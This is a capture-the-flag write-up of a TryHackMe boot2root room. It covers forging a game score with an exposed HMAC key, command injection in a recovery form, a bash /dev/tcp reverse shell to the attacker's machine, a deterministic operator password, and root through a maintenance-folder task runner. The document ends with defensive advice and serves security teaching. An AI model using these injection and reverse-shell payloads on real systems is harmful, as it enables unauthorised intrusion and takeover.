# SQ1: The Unwinnable Game

**Room:** [SQ1: The Unwinnable Game](https://tryhackme.com/room/sq1-the-unwinnable-game-se4d)

**Difficulty:** Easy

**Category:** Boot2Root

**Date:** December 2026

![Room completed: 100%](screenshots/00-room-completed.png)

## Objective

The room drops you into a story where a town (Cypher Creek) has been "locked up" for 5 years by a ransomware-style arcade game running on a portal in the town square. The game is unbeatable on purpose — the real objective is to attack the box behind the portal, get a foothold, escalate privileges, and figure out who is actually behind it, all while collecting 5 flags along the way.

## Tools Used

- `nmap`
- Firefox Developer Tools (Console, Network tab, view-source)
- `nc` (netcat) for a reverse shell listener
- Bash (manual command injection, privilege escalation)
- Python 3 (running the box's own `keygen.py`)

## Steps

### 1. Recon

I started with an nmap scan against the target:

```bash
nmap -sV 10.128.187.127
```

Output showed two open ports:

```
22/tcp    open  ssh      OpenSSH 9.6p1 Ubuntu
31337/tcp open  http     Werkzeug httpd 3.1.9 (Python 3.12.3)
```

Port 31337 running Werkzeug told me this was a Flask app, and since it's the classic "elite" port, I figured this was the main target — the "game" from the room's story.

![nmap scan results](screenshots/01-nmap-scan.png)

### 2. The Yeti's Ransom Portal — client-side trust flaw

Visiting `http://10.128.187.127:31337` loaded a whack-a-mole style game ("click the Yeti before he vanishes"). Viewing the page source showed it loaded two scripts: `sha256.js` and `game.js`. Shipping your own hashing library client-side is usually a red flag, so I pulled `game.js` next.

![The Yeti's Ransom Portal game](screenshots/02-ransom-portal.png)

Inside `game.js` I found:

```js
const SCORE_SECRET = "yeti-loves-round-numbers";
...
async function submitScore(finalScore) {
  const sig = hmacSha256Hex(SCORE_SECRET, String(finalScore));
  const res = await fetch("/api/score", {
    method: "POST",
    headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ score: finalScore, sig }),
  });
  ...
}
```

The score is signed with an HMAC, but the secret key used to sign it is sitting in plain text in the JavaScript I just downloaded. That means I don't need to win the game at all — I can forge a valid signature for any score I want, because I have the same key the server has.

I opened the browser console (F12 → Console) on the game page — since `game.js` was already loaded, its functions were available to call directly — and ran:

```js
submitScore(999999)
```

This called the page's own `submitScore` function with a fake score, which internally computed a valid signature using the exposed secret and sent it to `/api/score`. The server accepted it and redirected me to `/vault`.

![Browser console used to call submitScore(999999) directly](screenshots/03b-devtools-submitscore.png)

**What I learned:** this is a textbook example of why you never trust the client to enforce game logic or scoring. Any value or secret the server depends on, if it's shipped to the browser, can be read and reused by the client.

### 3. Flag 1

The `/vault` page displayed the first flag directly:

```
[redacted]
```

![Vault page after the forged score redirect, with flag 1 (redacted)](screenshots/03c-vault-redirect-flag1.png)

### 4. The vault's recovery form — command injection

`/vault` had a "File recovery" form asking for a household name, which it said would be pulled back out of a "Cypher Stream" by "the relay." I checked `vault.js`:

```js
const res = await fetch("/api/recover", {
  method: "POST",
  headers: { "Content-Type": "application/x-www-form-urlencoded" },
  body: "household=" + encodeURIComponent(household),
});
```

I submitted a normal household name (`creekside_inn`) first, and the response came back as a sequence of `echo`-style status lines ("searching... found... decrypting... restoring..."), which read exactly like shell script output. That was a strong hint the household value was being passed straight into a shell command.

I tested with a basic command chaining payload:

```
creekside_inn && id
```

The response included:

```
uid=1001(relay) gid=1001(relay) groups=1001(relay)
```

This confirmed command injection, and also told me the service runs as a user literally named `relay` — matching the room's "relay" theme used in later flag questions.

![Command injection confirmed via the household field, returning uid=1001(relay)](screenshots/03-command-injection-confirmed.png)

### 5. Foothold — reverse shell as `relay`

I started a listener on my attacking machine:

```bash
nc -lvnp 4444
```

Then found my actual VPN (`tun0`) interface IP with `ip a` (important — my first attempt used the wrong local interface IP and the shell never connected). With the correct `tun0` IP, I submitted:

```
creekside_inn && bash -c 'bash -i >& /dev/tcp/<my_tun0_ip>/4444 0>&1'
```

This connected back to my listener as `relay`:

```
relay@tryhackme-2404:~/relay-app$
```

![Reverse shell connecting back as the relay user](screenshots/04-reverse-shell-foothold.png)

**What I learned:** always double check which network interface actually routes to the target over the VPN — a reverse shell payload with the wrong IP just silently times out with no useful error, which can be confusing to debug.

### 6. Flag 2 — user.txt

Once stabilized with a proper shell, I checked the home directory:

```bash
ls -la /home/relay
cat /home/relay/user.txt
```

```
[redacted]
```

![user.txt (flag 2) read from /home/relay](screenshots/05-flag2-user-txt.png)

### 7. Reading the app source

I pulled up the relay app's own source code:

```bash
cat app.py
```

The code confirmed both vulnerabilities I'd already found, with the developer's own comments calling them out as intentional:

```python
SCORE_SECRET = "yeti-loves-round-numbers"
# Deliberately exposed to the client too... A signature only proves
# possession of the key, and this key ships in the bundle.

cmd = "/opt/cypher-stream/recover.sh " + household
# Deliberately vulnerable: the household name is concatenated straight
# into the shell command that drives the recovery helper.
```

### 8. Flag 3 — notes left behind

Searching the box for anything flag- or note-related:

```bash
find / -iname "*flag*" -type f 2>/dev/null
```

turned up `/opt/cypher-stream/flag_enum.txt`. Running it directly as a command:

```bash
/opt/cypher-stream/flag_enum.txt
```

returned:

```
/opt/cypher-stream/flag_enum.txt: line 1: [redacted]: command not found
```

The flag was sitting as plain text inside the file, surfaced through the shell's "command not found" error when I tried to execute it. This matched the question "the relay left notes to itself" — the flag had literally been hiding in a comment/notes file.

![flag_enum.txt executed as a command, leaking flag 3 (redacted) in the error](screenshots/06-flag3-notes.png)

### 9. Flag 4 — a deterministic password

Looking around `/opt/cypher-stream/`, I found two more interesting files: `keygen.py` and `relay-maintenance-runner.py` (the latter owned by root but world-readable).

`keygen.py` turned out to be a password generator for an `operator` account:

```python
ROTATION_SALT = "ransommit-cypher-2026"

def operator_password() -> str:
    hostname = socket.gethostname()
    digest = hashlib.sha256((hostname + ROTATION_SALT).encode()).hexdigest()
    return digest[:16]
```

It derives the operator's password from the box's own hostname plus a fixed salt — same inputs always produce the same password, no matter how many times the machine gets re-imaged. I ran it directly on the target:

```bash
python3 /opt/cypher-stream/keygen.py
```

![Running keygen.py on the target to generate the operator password (redacted)](screenshots/07-keygen-password.png)

which gave me a 16-character password, then used it to switch users:

```bash
su operator
```

Once in, I found flag 4 right away:

```bash
cat /home/operator/operator.txt
```

```
[redacted]
```

![operator.txt (flag 4) and the earlier password prompt, both redacted](screenshots/08-flag4-operator-txt.png)

This matched the question "the same recipe, every time" — the password generation is deterministic, so the same "recipe" produces the same result on every deployment.

### 10. Flag 5 — privilege escalation to root

`/home/operator/README` explained the privilege model directly:

> "You don't get sudo. Whatever needs doing that requires root... drop it in maintenance/ and it gets picked up and actioned within a few seconds."

This matched what I'd already seen in `relay-maintenance-runner.py`: a loop (presumably running as root) that watches `/home/operator/maintenance/`, executes any regular file owned by `operator` as a bash script, and then deletes it.

Since I was now logged in as `operator`, any file I dropped in that directory would be owned by me and get executed as root. I wrote a small script, one line at a time (multi-line pastes kept breaking in the raw reverse shell):

```bash
echo '#!/bin/bash' > /home/operator/maintenance/task.sh
echo 'cat /root/root.txt > /tmp/root_flag.txt' >> /home/operator/maintenance/task.sh
echo 'chmod 666 /tmp/root_flag.txt' >> /home/operator/maintenance/task.sh
```

Within a few seconds the file was gone from the maintenance directory — picked up and run by the maintenance runner (it calls `bash <path>` directly, so the script didn't even need +x permissions). I then read the result:

```bash
cat /tmp/root_flag.txt
```

```
[redacted]
```

![Reading /tmp/root_flag.txt after the maintenance runner executed the dropped script as root (flag 5 redacted)](screenshots/09-flag5-root.png)

This answered "who really runs the relay" — not the Yeti of local legend, but an unattended root-level automation process that trusted anything dropped by the `operator` account.

## Problems I Faced and How I Fixed Them

- **Wrong IP for the reverse shell.** My first attempt used my local network interface IP instead of my VPN (`tun0`) IP, so the payload silently timed out. Checking `ip a` and specifically using the `tun0` address fixed it.
- **Raw shell instability.** The initial reverse shell had no real TTY, so multi-line commands and `clear` didn't behave correctly ("TERM environment variable not set", mashed-together output). I stabilized it with:
  ```bash
  python3 -c 'import pty; pty.spawn("/bin/bash")'
  ```
  followed by backgrounding it, running `stty raw -echo; fg` on my attacking machine, then `export TERM=xterm` and `reset` inside the shell.
- **Multi-line `printf`/`echo` payloads breaking.** Writing the maintenance script with embedded `\n` escapes got mangled in the unstable shell. Switching to one plain `echo ... >>` command per line fixed it.
- **A typo in the operator password.** I mistyped one character copying the generated password by hand into `su`, which caused an authentication failure. Re-checking the generated string character by character against what I typed fixed it.

## What I Learned

- Never trust client-side logic or secrets to protect anything the server cares about — if a signing key or validation rule ships in the browser bundle, it can be read and reused.
- String concatenation into shell commands (`cmd = "/opt/cypher-stream/recover.sh " + household`) is a direct path to command injection; user input should never be passed straight into `shell=True` calls.
- A "deterministic" secret generation scheme (same hostname + same salt = same password every time) isn't a secret at all if an attacker can run the generator themselves.
- An automation process that blindly trusts files by ownership alone (rather than also checking who could have created that ownership) is a privilege escalation path — if a lower-privileged account can own a file in a watched directory, and a higher-privileged process executes it unconditionally, that trust boundary is broken.

## How to Defend Against This

- Keep all score/validation signing secrets server-side only; never ship signing keys to the client.
- Never concatenate user input into a shell command string; use parameterized subprocess calls (e.g. `subprocess.run([...], shell=False)`) or strict allow-list validation of input.
- Avoid deterministic secret generation from static, guessable inputs (hostname, fixed salts); use properly random, securely stored credentials instead.
- Don't let an unattended root process execute arbitrary files dropped by a lower-privileged account — require the task runner to validate content, not just file ownership, or avoid this pattern entirely in favor of a proper, audited privilege escalation mechanism (e.g. scoped `sudo` rules).
